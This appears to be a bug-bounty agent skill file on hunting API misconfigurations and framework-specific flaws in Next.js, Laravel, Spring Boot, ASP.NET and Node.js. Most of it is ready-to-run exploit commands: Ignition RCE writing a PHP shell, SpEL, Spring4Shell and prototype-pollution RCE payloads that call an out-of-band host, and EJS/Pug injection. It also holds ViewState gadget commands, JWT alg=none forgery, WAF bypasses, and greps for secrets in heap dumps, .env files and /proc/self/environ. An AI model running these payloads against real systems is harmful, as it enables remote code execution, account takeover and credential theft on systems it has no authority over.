---
name: framework-specific-hunting
description: "Hunt API security misconfiguration — mass assignment, JWT attacks, prototype pollution, HTTP verb tampering. Mass assignment: send {is_admin:true, role:admin, verified:true} on profile/account/reset endpoints — server blindly applies. JWT: alg=none, weak HMAC bruteforce, kid path traversal, JWK injection, token confusion. Prototype pollution: __proto__ injection in JSON merge / Object.assign / lodash _.merge → polluted prototype reaches sink (RCE in Node, XSS in browser). HTTP verb: GET-bypass-CSRF, X-HTTP-Method-Override, TRACE enabled. Detection: API responses with extra fields, JWTs in headers (decode at jwt.io). CORS misconfiguration (reflect-any-origin, null origin, subdomain-regex bypass, postMessage) is owned by hunt-cors. Use when hunting API misconfigs, JWT flaws, mass-assignment, prototype pollution."
capability_id: framework-specific-hunting
doc_id: framework-specific-hunting
category: web
vuln_class: rce
impact_tier: 1
decision: adopt
canonical: bughunter/hunt-api-misconfig
sources:
  - bughunter/hunt-laravel
  - bughunter/hunt-springboot
  - bughunter/hunt-nextjs
  - bughunter/hunt-nodejs
  - bughunter/hunt-aspnet
  - bughunter/hunt-grpc
  - bughunter/hunt-api-misconfig
tags: [rce, deserialization, ssrf, sqli, xss, idor, xxe, ssti, lfi, path-traversal, auth-bypass, priv-esc, account-takeover]
---
## 12. API SECURITY MISCONFIGURATION

### Mass Assignment
```javascript
User.update(req.body)  // body has {"role": "admin"} → privilege escalation
```

### JWT None Algorithm
```python
header = {"alg": "none", "typ": "JWT"}
payload = {"sub": 1, "role": "admin"}
token = base64(header) + "." + base64(payload) + "."  # no signature
```

### JWT RS256 → HS256 Algorithm Confusion
```python
# Get server's public key from /.well-known/jwks.json
# Sign token with public key as HMAC secret
token = jwt.encode({"sub": "admin", "role": "admin"}, pub_key, algorithm="HS256")
# Server uses RS256 key as HS256 secret → accepts it
```

### Prototype Pollution
```javascript
// Server-side — Node.js merge without protection
{"__proto__": {"admin": true}}
{"constructor": {"prototype": {"admin": true}}}
// URL: ?__proto__[isAdmin]=true&__proto__[role]=superadmin
```

### CORS Exploitation
```bash
# Test: reflected origin + credentials
curl -s -I -H "Origin: https://evil.com" https://target.com/api/user/me
# If: Access-Control-Allow-Origin: https://evil.com + Access-Control-Allow-Credentials: true
# → CRITICAL: attacker reads credentialed responses
```

---

## OData $filter / $select / $expand WAF-Blacklist Bypass (2024-2026 surface)

OData (Open Data Protocol) is the query layer behind **SharePoint, Microsoft Dynamics 365 / Power Platform, SAP NetWeaver Gateway / Fiori,** and any ASP.NET WebAPI project using `Microsoft.AspNetCore.OData`. It exposes SQL-shaped query operators (`eq`, `ne`, `and`, `or`, `substringof`, `startswith`, `tolower`, `concat`, `replace`) that look SQL-ish but are NOT SQL — meaning keyword-blacklist WAFs routinely fail open on OData traffic.

### Attack class 1 — Boolean-logic blind extraction via `startswith` / `substringof`

```
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'a')
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'aa')
```

Iterate prefix character-by-character; cardinality of the response (or `@odata.count`) is the boolean oracle that confirms the prefix is correct. No SQLi engine needed, no `'`/`--` characters — the WAF sees only legitimate OData keywords. Extracted Microsoft Dynamics 365 / Power Apps Portals **password hashes, names, emails, addresses, financial data** in Dec 2023; Microsoft patched May 2024. ([Stratus Security writeup](https://www.stratussecurity.com/post/critical-microsoft-365-vulnerability), [The Hacker News coverage Jan 2025](https://thehackernews.com/2025/01/severe-security-flaws-patched-in.html))

### Attack class 2 — `$orderby` / `$select` column-disclosure bypass

```
GET /api/data/v9.0/contacts?$orderby=emailaddress1 desc&$select=fullname
```

`$orderby` accepts column names the user has no `$select` permission for, but the engine still sorts on them — the returned order leaks the protected column. Column-level ACLs are enforced on the projection (`$select`) but NOT on `$orderby` / `$filter` — same protected column, different code path. Second Stratus finding in the same Dynamics 365 disclosure; "more dangerous than the first because it directly returned the data" per Stratus.

### Attack class 3 — `$batch` multipart/mixed → per-request WAF signatures miss sub-operations

```
POST /odata/$batch  Content-Type: multipart/mixed; boundary=batch_1
--batch_1
Content-Type: application/http
GET Users?$filter=1 eq 1 HTTP/1.1
--batch_1--
```

WAFs that scan only the outer request body (or that don't natively parse `multipart/mixed`) skip every inner operation. ModSecurity refused `multipart/mixed` historically ([Issue #3296](https://github.com/owasp-modsecurity/ModSecurity/issues/3296)); F5 added native batch parsing only in Advanced WAF v16.1 ([F5 SAP-Fiori advisory](https://www.f5.com/company/blog/securing-sap-fiori-http-batched-requests-odata-with-f5-advance)). The 2025 WAFFLED paper ([arXiv 2503.10846](https://arxiv.org/html/2503.10846v1)) generalises the parsing-discrepancy bypass class across 5 major WAFs.

### Attack class 4 — Encoded / non-canonical operator → keyword-blacklist bypass

```
GET /api?%24filter=Name%20eq%20'x'%20or%201%20eq%201   # URL-encoded $
GET /api?%2524filter=...                                # double-encoded
GET /Users(1)/$value                                    # path-segment style
```

Mixed-case operators (`Eq`, `EQ`) and obscure ones (`substringof`, `tolower`, `concat`, `replace`) look unlike `SELECT`/`UNION` so SQLi-keyword signatures never fire. WAFs that key on the literal string `$filter` see neither form — but the OData server normalises both before evaluating the predicate. Documented since Kalra Black Hat AD 2012; canonical OData-vs-WAF impedance mismatch. ([OWASP Double Encoding](https://owasp.org/www-community/Double_Encoding))

### Attack class 5 — OData → real SQLi when library passes filter raw

```
$filter=Name eq 'x'); DROP TABLE Users--'
```

Only triggers when the OData layer string-concatenates into SQL instead of using LINQ. Documented in [OData/WebApi Issue #2352](https://github.com/OData/WebApi/issues/2352). The XML-deserialisation variant: **CVE-2019-17554** (Apache Olingo OData 4.0.0-4.6.0, XXE via `<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///etc/passwd">]>` in `application/xml` body, CVSS 7.5). DoS variant: **CVE-2018-8269** (Microsoft.Data.OData deep `$filter` recursion → stack overflow).

### Bonus — `$expand` navigation-property IDOR

```
GET /Orders?$expand=Customer($expand=PaymentMethods($expand=Card))
```

Authorisation decorators applied to top-level entity sets; the engine joins along navigation properties without re-checking ACL on the joined entity. Same root cause as the 2021 PowerApps Portals 38M-record mass leak ([UpGuard writeup](https://www.upguard.com/breaches/power-apps)).

### Detection heuristics

- Response headers: `OData-Version: 4.0` / `DataServiceVersion: 3.0`; URL paths `/_api/`, `/odata/`, `/_vti_bin/`, `/api/data/v9.x/`, `/sap/opu/odata/`.
- Try `$metadata` → if anonymous, the full schema (entity sets, navigation properties, function imports) is yours.
- Probe each entity set with `$filter=1 eq 1`, `$top=1`, `$select=*`, then `$orderby=<column-you-shouldnt-see>` for column-level ACL.
- Send the same payload three ways (`$filter=`, `%24filter=`, `%2524filter=`) and through `$batch` — divergent WAF behaviour confirms the parser-discrepancy bug.

---

## NSwag / Swagger / OpenAPI Spec Exposure (2024-2026 surface)

NSwag is the Swagger/OpenAPI toolchain for ASP.NET Core. Default routes (`/swagger`, `/swagger/v1/swagger.json`, `/swagger/index.html`) ship enabled in many .NET 6/7/8 projects and developers leave them on in production. The exposed spec discloses every endpoint, HTTP methods, parameter names + types + formats + max-lengths, models, validation rules — a complete attack-map in JSON.

### Default discovery paths (cross-references `web2-recon`)

```
# NSwag / Swashbuckle (ASP.NET Core)
/swagger, /swagger/index.html, /swagger/v1/swagger.json, /swagger/v2/swagger.json, /swagger/v3/swagger.json
/swagger-ui, /swagger-ui/, /swagger-ui.html, /api-docs
/nswag, /nswag/index.html, /api/swagger, /api/swagger.json, /api/openapi.json

# Generic OpenAPI
/openapi, /openapi.json, /openapi.yaml, /.well-known/openapi.json

# Java / Spring (Springfox / springdoc)
/v2/api-docs, /v3/api-docs, /v3/api-docs.yaml, /swagger-resources

# Python (FastAPI / Connexion)
/docs, /redoc, /openapi.json

# Quarkus
/q/openapi, /q/swagger-ui

# GraphQL adjacent
/graphql, /graphiql, /playground, /altair, /voyager
```

Tools: `kiterunner` natively eats OpenAPI; `sj` (Swagger Jacker), `apidetector`, `XSSwagger`.

### Attack chains

**A. Spec disclosure → mass IDOR / BOLA.** Spec lists every `GET /api/v1/users/{userId}/...`. `jq '.paths | keys' swagger.json` → swap `{userId}` for victim's ID via Autorize/`ffuf -mc 200`. Common case: spec leaks `/api/admin/users/{id}/reset-password` documented but missing `[Authorize(Roles="Admin")]` on the controller — low-priv ATO.

**B. Spec disclosure → mass-assignment payload construction.** `components.schemas.UserUpdateDto` enumerates every model field including `isAdmin`, `emailVerified`, `tenantId`, `role`. Attacker copies the schema verbatim into `PATCH /users/me` and adds the privileged fields. Server's `[FromBody]` binder accepts them when DTOs aren't split into read-vs-write models.

**C. Hidden endpoints.** Specs document `/internal/*`, `/debug/*`, `/v0/*`, `/legacy/*` routes that no front-end UI references. Reachable but uncovered by WAF rules and often skipped during auth reviews.

**D. Swagger UI configUrl takeover.** Swagger UI loads its config from `?configUrl=`. If unsanitised, attacker hosts an evil OpenAPI spec, sends victim a link to the *legitimate* Swagger UI with `?configUrl=https://evil/spec.json`. Spec routes point back at the legitimate origin so the victim's "Try It Out" clicks fire same-origin authenticated requests. ([HackerOne #3124103 — U.S. DoD Swagger UI Injection, May 2025](https://hackerone.com/reports/3124103))

### Disclosed cases

- **CVE-2018-25031** — Swagger UI ≤ 4.1.2 spec-injection via URL parameter; affects org.webjars:swagger-ui broadly (embedded in Swashbuckle and NSwag bundles). _(NVD-verified 2026-10-21: still accurate — remote OpenAPI-spec spoofing, ≤ 4.1.2, CVSS 4.3; NVD notes the claimed 4.1.3 fix is incomplete, so treat 4.1.3 as potentially affected too.)_
- **Swagger UI DOM XSS (3.14.1 → 3.38.0)** — outdated bundled DOMPurify + remote-spec-load → arbitrary JS in victim browser ([Vidoc Security Lab writeup](https://blog.vidocsecurity.com/blog/hacking-swagger-ui-from-xss-to-account-takeovers), [PortSwigger Daily Swig](https://portswigger.net/daily-swig/widespread-swagger-ui-library-vulnerability-leads-to-dom-xss-attacks)). Reported live on PayPal, Atlassian, Microsoft, GitLab, Yahoo.
- **HackerOne #3124103** — U.S. Department of Defense, Swagger UI Injection (May 2025).
- **HackerOne #2534300** — Ionity GmbH, HTML injection in Swagger UI.
- **HackerOne #1656650** — Reflected XSS via Swagger UI `url=` parameter.
- **CloudSEK threat-intel (2024)** — actors abuse exposed `swagger-ui` to invoke a verified-business WhatsApp send-message endpoint, impersonating the company to its customers. 6,000+ exposed Swagger UI instances on Shodan at time of writing. ([CloudSEK report](https://www.cloudsek.com/threatintelligence/threat-actors-use-exposed-swagger-ui-to-misuse-a-companys-endpoints-and-target-customers))
- **CVE-2023-38337** — `rswag` (Ruby Swagger toolchain) directory traversal — reminder that the spec endpoint is itself an attack surface.

### Detection checklist

1. httpx-probe every path above across the full subdomain set; flag 200 with `Content-Type: application/json` AND body matching `"swagger"` or `"openapi"`.
2. For every hit: `jq '.paths | keys' swagger.json` → feed to kiterunner / Autorize.
3. `jq '.components.schemas' swagger.json` → mass-assignment field candidates.
4. Banner the Swagger UI HTML for version string; map to the CVE-2018-25031 / DOM-XSS table.
5. Test `?configUrl=` and `?url=` parameter handling on every Swagger UI hit.

---

## Related Skills & Chains

- **`hunt-ato`** — Mass assignment on signup/profile is the fastest path to admin. Chain primitive: API mass assignment + `hunt-ato` → `role=admin` set on signup → ATO via privileged role on first login.
- **`hunt-auth-bypass`** — JWT flaws collapse the entire auth layer. Chain primitive: JWT `alg=none` + `hunt-auth-bypass` → impersonate any user by setting `sub` to victim ID, no signature required.
- **`hunt-rce`** — Prototype pollution gadgets in Node.js dependencies (lodash, mongoose, jQuery) reach `child_process.spawn`. Chain primitive: Prototype pollution (`__proto__.shell=true`) + `hunt-rce` (Node.js gadget chain) → RCE on the API node.
- **`hunt-subdomain`** — CORS regex with wildcard subdomain trusts a takeoverable host. Chain primitive: CORS allowlist `*.target.com` + subdomain takeover → attacker-controlled origin reads credentialed API responses.
- **`security-arsenal`** — Load the JWT Attack Payloads section (alg=none, kid path traversal, JWK injection, embedded JWK) and the Mass-Assignment Field Wordlist (`is_admin`, `role`, `verified`, `permissions`, `org_id`, `tenant_id`).
- **`triage-validation`** — Apply the Server-Policy-vs-State gate: a permissive CORS header alone is informational; demonstrate actual cross-origin credentialed read of sensitive data before reporting.

---

## Field techniques (bb context)

> Sources: recon-skills (MIT) — hunt-nextjs, hunt-laravel, hunt-springboot, hunt-aspnet, hunt-nodejs.

### Next.js

**Fingerprint**
```bash
# Build ID + version
curl -s https://$TARGET/ | grep -oP '"buildId":"[^"]+"'
curl -sI https://$TARGET/ | grep -i "x-powered-by\|x-nextjs"
BUILD_ID=$(curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+')

# Source map exposure — if .map files return 200 + JSON, server-side code is exposed
curl -s "https://$TARGET/_next/static/chunks/pages/index.js.map" | head -3
curl -s "https://$TARGET/_next/static/chunks/main.js.map" | head -3
```

**Server Actions auth bypass** (Next.js 14+)
```bash
# Extract action IDs from HTML / JS bundles
curl -s https://$TARGET/ | grep -oP '"action":"[a-f0-9]+"'
grep -r "createActionURL\|\$\$ACTION_" recon/$TARGET/ --include="*.js" 2>/dev/null

# Call Server Action directly without auth (Next-Action header carries action ID)
curl -s -X POST https://$TARGET/target-page \
  -H "Next-Action: ACTION_ID_HERE" \
  -H "Content-Type: multipart/form-data; boundary=----" \
  -H "Cookie: " \
  --data-raw $'------\r\nContent-Disposition: form-data; name="1"\r\n\r\n[]\r\n------\r\n'
# Confirmed if action executes / returns data with no valid session
```

**Middleware auth bypass** — middleware often skips `/_next/static` and `/_next/data` paths
```bash
# Protected route direct
curl -s -o /dev/null -w "%{http_code}" https://$TARGET/admin/dashboard

# SSG/ISR JSON — middleware matcher may not apply
curl -s "https://$TARGET/_next/data/$BUILD_ID/admin/dashboard.json"

# Encoded path traversal
curl -s "https://$TARGET/%5Fnext/data/$BUILD_ID/admin/users.json"
curl -s "https://$TARGET/_next/data/$BUILD_ID/..%2Fadmin%2Fusers.json"
```

**`/_next/image` SSRF** (CVE-2024-34351 — Server Actions SSRF via Host header, fixed 14.1.1; `/_next/image` is a separate allowlist-gated path) _(NVD-verified 2026-10-21: still accurate — Next.js Server Actions SSRF via Host header, CWE-918, patched 14.1.1; the CVE itself is the Server-Actions bug, not the `/_next/image` path, which this line already distinguishes.)_
```bash
# OOB-only confirmation — 200 + optimized image body is NOT proof alone
COLLAB="http://UNIQUE.COLLAB_HOST"
curl -s "https://$TARGET/_next/image?url=$COLLAB/nextjs-ssrf&w=64&q=75"
curl -s "https://$TARGET/_next/image?url=http://169.254.169.254/latest/meta-data/&w=64&q=75"
# Confirm via Interactsh/Collaborator callback; status code alone is never sufficient
```

**ISR cache poisoning** — user input reaching cached page content
```bash
MARK="zqx$(date +%s)"
# 1) Inject marker into query param that influences page content
curl -s "https://$TARGET/blog/post?preview=<b>$MARK</b>" -o /dev/null
# 2) Fetch clean URL from a fresh client — if marker persists it's cached
curl -si "https://$TARGET/blog/post" | grep -iE "$MARK|x-nextjs-cache|age:"
# On-demand revalidation endpoint (secret guess)
curl -s "https://$TARGET/api/revalidate?secret=secret&path=/blog/post"
```

**RSC payload + env leakage** — `__NEXT_DATA__` in HTML may contain server-side props not intended for clients
```bash
curl -s https://$TARGET/ | python3 -c "import sys,json,re; d=re.search(r'__NEXT_DATA__\s*=\s*(\{.+?\})</script',sys.stdin.read(),re.S); print(json.dumps(json.loads(d.group(1)),indent=2)[:2000]) if d else print('no __NEXT_DATA__')"
# Debug stack frame endpoint (development builds left in production)
curl -s "https://$TARGET/__nextjs_original-stack-frame?isServer=true&errorMessage=&file=pages%2Findex.js&methodName=&lineNumber=1&column=1"
```

**Severity guide:** Server Action auth bypass (data mutation) → High/Critical; `/_next/image` SSRF → cloud metadata = Critical; middleware bypass → admin panel = High; source map only = Low-Medium.

---

### Laravel

**Fingerprint**
```bash
curl -sI https://$TARGET/ | grep -i "x-powered-by\|laravel_session\|laravel_token"
curl -s "https://$TARGET/" | grep -i "laravel\|csrf_token\|_token"
curl -s "https://$TARGET/storage/" -o /dev/null -w "%{http_code}"  # 403 = storage/ exists
```

**Debug mode + Ignition RCE (CVE-2021-3129)** — Laravel < 8.4.2 + `APP_DEBUG=true` _(NVD-verified 2026-10-21: still accurate — Ignition < 2.5.2 as used in Laravel < 8.4.2 with debug mode, unauth RCE, CVSS 9.8, CISA KEV with known ransomware use.)_
```bash
# Check if debug mode is ON (stack trace on any error)
curl -s "https://$TARGET/nonexistent-route-xyz" | grep -i "app_debug\|laravel\|ignition"

# Ignition execute-solution RCE (no auth required on vulnerable versions)
curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{"solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
       "parameters": {"variableName": "x", "viewFile": "php://filter/write=convert.base64-decode/resource=/var/www/html/public/shell.php"},
       "exceptionClass": "ErrorException", "exceptionMessage": "test"}'
# Full PoC: https://github.com/ambionics/laravel-exploits
```

**Telescope + Horizon** — admin dashboards sometimes left open
```bash
curl -s "https://$TARGET/telescope" | grep -i "laravel telescope\|requests\|queries"
curl -s "https://$TARGET/telescope/api/requests" | python3 -m json.tool | head -50
curl -s "https://$TARGET/horizon" | grep -i "laravel horizon\|jobs\|queues"
# Telescope: full req/resp logs, DB queries, Redis cmds, env vars, scheduled jobs
# Horizon: queue job payloads (may contain API keys, PII, credentials)
```

**`.env` + `APP_KEY` exposure → ATO**
```bash
curl -s "https://$TARGET/.env" | grep -i "app_key\|db_password\|mail_password\|aws"
# If APP_KEY leaked: forge encrypted Laravel session cookie → ATO
# Tool: php-laravel-cookie-forge or laravel-cookie-decrypt
```

**Signed URL bypass** — `URL::signedRoute` validates signature but may skip extra params
```bash
# Get a legitimate signed URL (e.g., email unsubscribe link)
# Test: add extra params — does signature still validate?
curl -s "https://$TARGET/unsubscribe?user=VICTIM_ID&signature=VALID_SIG&extra_param=injected"
```

**Cookie deserialization** — if `APP_KEY` is known, forge malicious serialized PHP object
```bash
# Requires APP_KEY; use phpggc gadget chains
phpggc Laravel/RCE6 system id | php -r 'echo base64_encode(file_get_contents("php://stdin"));'
# Then encrypt with APP_KEY and set as laravel_session cookie
```

**Chain:** Debug mode ON → CVE-2021-3129 = Critical RCE; `.env` + `APP_KEY` → cookie forge → Critical ATO; Telescope/Horizon open → High credential theft.

---

### Spring Boot

**Fingerprint**
```bash
curl -sI https://$TARGET/ | grep -i "x-application-context\|whitelabel"
curl -s "https://$TARGET/nonexistent" | grep -i "whitelabel error page\|spring"
curl -s "https://$TARGET/actuator" | python3 -m json.tool 2>/dev/null | grep -i "links\|_links"
```

**Actuator endpoint enumeration** — require JSON Content-Type, not just HTTP 200
```bash
BASE="https://$TARGET/actuator"
for EP in env heapdump threaddump mappings beans metrics loggers info health \
          configprops shutdown trace httptrace auditevents sessions scheduledtasks \
          caches flyway liquibase refresh restart; do
  BODY=$(curl -s -H "Accept: application/json" "$BASE/$EP")
  CT=$(curl -s -o /dev/null -w "%{content_type}" -H "Accept: application/json" "$BASE/$EP")
  if echo "$CT" | grep -qi "json" && ! echo "$BODY" | grep -qi "Whitelabel Error Page\|<html"; then
    echo "[+] EXPOSED: $BASE/$EP"
  fi
done

# Get secrets from /env
curl -s "$BASE/env" | python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key\|token" | head -20

# Get full API surface from /mappings
curl -s "$BASE/mappings" | python3 -m json.tool 2>/dev/null | grep -oP '"pattern":"\K[^"]+' | sort
```

**Heap dump analysis** — download and grep for secrets (can be 100MB+)
```bash
curl -s "$BASE/heapdump" -o /tmp/heapdump.hprof
strings /tmp/heapdump.hprof | grep -iE "(password|secret|api.?key|token|bearer|private.?key)" | sort -u | head -50
strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u   # AWS keys
strings /tmp/heapdump.hprof | grep -oP "sk_live_[A-Za-z0-9]+" | sort -u  # Stripe keys
strings /tmp/heapdump.hprof | grep -oP "Bearer [A-Za-z0-9._-]+" | sort -u
```

**H2 Console RCE** — in-memory DB admin UI exposed
```bash
curl -s "https://$TARGET/h2-console" | grep -i "h2 console\|login"
# If accessible: CREATE ALIAS cmd AS $$ String cmd(String x) throws Exception { Runtime.getRuntime().exec(x); return ""; }$$; CALL cmd('curl COLLAB_HOST/h2rce');
```

**SpEL injection** — Spring Expression Language in user-controlled fields
```bash
# Probe: #{7*7} should reflect 49
curl -s -X POST "https://$TARGET/api/user/name" -H "Content-Type: application/json" -d '{"name": "#{7*7}"}'

# RCE via OOB (exec() returns Process, not String — use curl callback):
curl -s -X POST "https://$TARGET/api/user/name" -H "Content-Type: application/json" \
  -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'

# CVE-2022-22963 — Spring Cloud Function SpEL via routing header
curl -s -X POST "https://$TARGET/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(\"curl COLLAB_HOST/spel-rce\")" \
  -d "test"
```

**Spring4Shell (CVE-2022-22965)** — Spring Framework < 5.3.18 + Tomcat → RCE via data binding
```bash
# Check version via /actuator/info or error banner
# PoC: POST to any Spring MVC endpoint with class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/
curl -s -X POST "https://$TARGET/any-mvc-endpoint" \
  --data "class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/malicious.jar!/"
# Full PoC: https://github.com/BobTheShoplifter/Spring4Shell-POC
```

**Jolokia JMX exposure** — remote code via MBean
```bash
curl -s "https://$TARGET/actuator/jolokia/list" | python3 -m json.tool | grep -i "exec\|invoke\|mlet"
# MLet MBean → load remote JAR → RCE
curl -s "https://$TARGET/actuator/jolokia/exec/com.sun.management:type=DiagnosticCommand/vmLog/arguments=!%7B!%22arguments!%22:!%5B!%22-Xlog:all=trace:file=/tmp/test.log!%22!%5D!%7D"
```

---

### ASP.NET

**Fingerprint + surface enumeration**
```bash
curl -sI https://$TARGET/ | grep -i "x-aspnet-version\|x-aspnetmvc-version\|x-powered-by: asp"
# Trigger version banner
curl -s -X POST "https://$TARGET/page.aspx" --data "__VIEWSTATE=AAAA"
# Probe diagnostic/log endpoints
for EP in trace.axd elmah.axd elmah.axd/?id=0 Elmah.axd ScriptResource.axd WebResource.axd; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/$EP")
  [[ "$CODE" == "200" ]] && echo "[+] $EP → $CODE"
done
# WCF service discovery
curl -s "https://$TARGET/" | grep -oP 'href="[^"]+\.svc[^"]*"' | sort -u
```

**ViewState deserialization** — signed-only = exploitable with machineKey
```bash
# Locate __VIEWSTATE forms
curl -s "https://$TARGET/page.aspx" | grep -oP 'name="__VIEWSTATE[^"]*" value="[^"]+"'

# Check if encrypted: __VIEWSTATEENCRYPTED value="" = signed-only (exploitable)
curl -s "https://$TARGET/page.aspx" | grep "__VIEWSTATEENCRYPTED"

# Dual-parser differential (proves two deserialization paths):
# Send XML-shaped ViewState — different error than garbage = dual-parser confirmed
curl -s -X POST "https://$TARGET/page.aspx" \
  --data "__VIEWSTATE=%3Cxss%2F%3E&__VIEWSTATEGENERATOR=DEADBEEF" | grep -i "corrupted\|invalid\|mac failed"
```

**machineKey recovery sources** (enables ViewState forge + cookie decrypt)
```bash
# ELMAH error log — may contain web.config fragments
curl -s "https://$TARGET/elmah.axd" | grep -i "machinekey\|validationkey\|decryptionkey"
# Public GitHub / source leak search:
# github.com search: "validationKey" "decryptionKey" site:target.com
# Once recovered: ysoserial.net TypeConfuseDelegate gadget → RCE
# ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c curl COLLAB_HOST/rce" --validationalg="SHA1" --validationkey="KEY" --generator="PAGE_GENERATOR" --viewstateuserkey="" --isdebug
```

**Telerik RadAsyncUpload RCE**
```bash
# Detect endpoint
curl -s "https://$TARGET/Telerik.Web.UI.WebResource.axd?type=rau" | grep -i "telerik\|raupostback"
# CVE-2017-11317 / CVE-2019-18935: exposed handler + known/guessable key → file write → RCE
# Tool: https://github.com/bao7uo/dp_crypto (key recovery) + ysoserial.net Telerik gadget
```

**Detection signatures:** `__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__VIEWSTATEENCRYPTED` (empty = signed-only), `ASP.NET_SessionId`, `.ASPXAUTH`, `Server: Microsoft-IIS`, `X-AspNet-Version`.

---

### Node.js

**Fingerprint**
```bash
curl -sI https://$TARGET/ | grep -i "x-powered-by: express\|x-powered-by: node"
curl -s "https://$TARGET/package.json"          # dependency list + versions
curl -s "https://$TARGET/package-lock.json"
curl -s "https://$TARGET/nonexistent-xyz" | grep -i "cannot GET\|express\|node"
```

**Prototype Pollution → RCE chains** (new vs generic `__proto__` coverage above — specific Node.js sinks)
```bash
# Sink 1: options.shell pollution (child_process)
curl -s -X POST https://$TARGET/api/update -H "Content-Type: application/json" \
  -d '{"__proto__": {"shell": "node", "NODE_OPTIONS": "--require /proc/self/fd/0"}}'

# Sink 2: lodash template sourceURL pollution (CVE-2021-23337)
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"__proto__": {"sourceURL": "\nreturn process.mainModule.require(\"child_process\").execSync(\"curl COLLAB_HOST/pp-rce\").toString()//"}}'

# Sink 3: EJS outputFunctionName pollution
curl -s -X POST https://$TARGET/api/template -H "Content-Type: application/json" \
  -d '{"__proto__": {"outputFunctionName": "x;process.mainModule.require(\"child_process\").execSync(\"curl COLLAB_HOST/ejs-pp\");x"}}'

# Confirm via Interactsh OOB callback — no reflection needed
```

**Express trust proxy — IP allowlist / rate-limit bypass**
```bash
# Spoof localhost to reach admin endpoints
curl -s -X POST https://$TARGET/api/admin/action \
  -H "X-Forwarded-For: 127.0.0.1" -H "Content-Type: application/json" -d '{"action": "test"}'
# Rate-limit bypass via rotating fake IPs
for i in $(seq 1 50); do
  curl -s https://$TARGET/api/login -H "X-Forwarded-For: 1.2.3.$i" \
    -d '{"email":"admin@test.com","password":"wrong"}' -o /dev/null -w "$i: %{http_code}\n"
done
```

**Template engine SSTI** — EJS / Pug / Handlebars
```bash
# EJS: probe with arithmetic
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"template": "<%= 7*7 %>"}'   # → 49 confirms SSTI
# EJS RCE
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"template": "<%= process.mainModule.require(\"child_process\").execSync(\"id\").toString() %>"}'

# Pug RCE
curl -s -X POST https://$TARGET/api/render -H "Content-Type: application/json" \
  -d '{"template": "- var x = root.process\n= x.mainModule.require(\"child_process\").execSync(\"id\")"}'
```

**`/proc/self/environ` exfil** (via LFI on Node.js file-serving routes)
```bash
curl -s "https://$TARGET/api/file?path=/proc/self/environ" | tr '\0' '\n' | grep -iE "aws|secret|key|token|password"
# Also try: /proc/self/cmdline, /proc/self/fd/0
```

**Chain:** Prototype pollution + EJS/lodash sink → Critical RCE; Express trust proxy → auth bypass + rate-limit bypass; SSTI → Critical RCE; `/proc/self/environ` LFI → cloud credential theft.
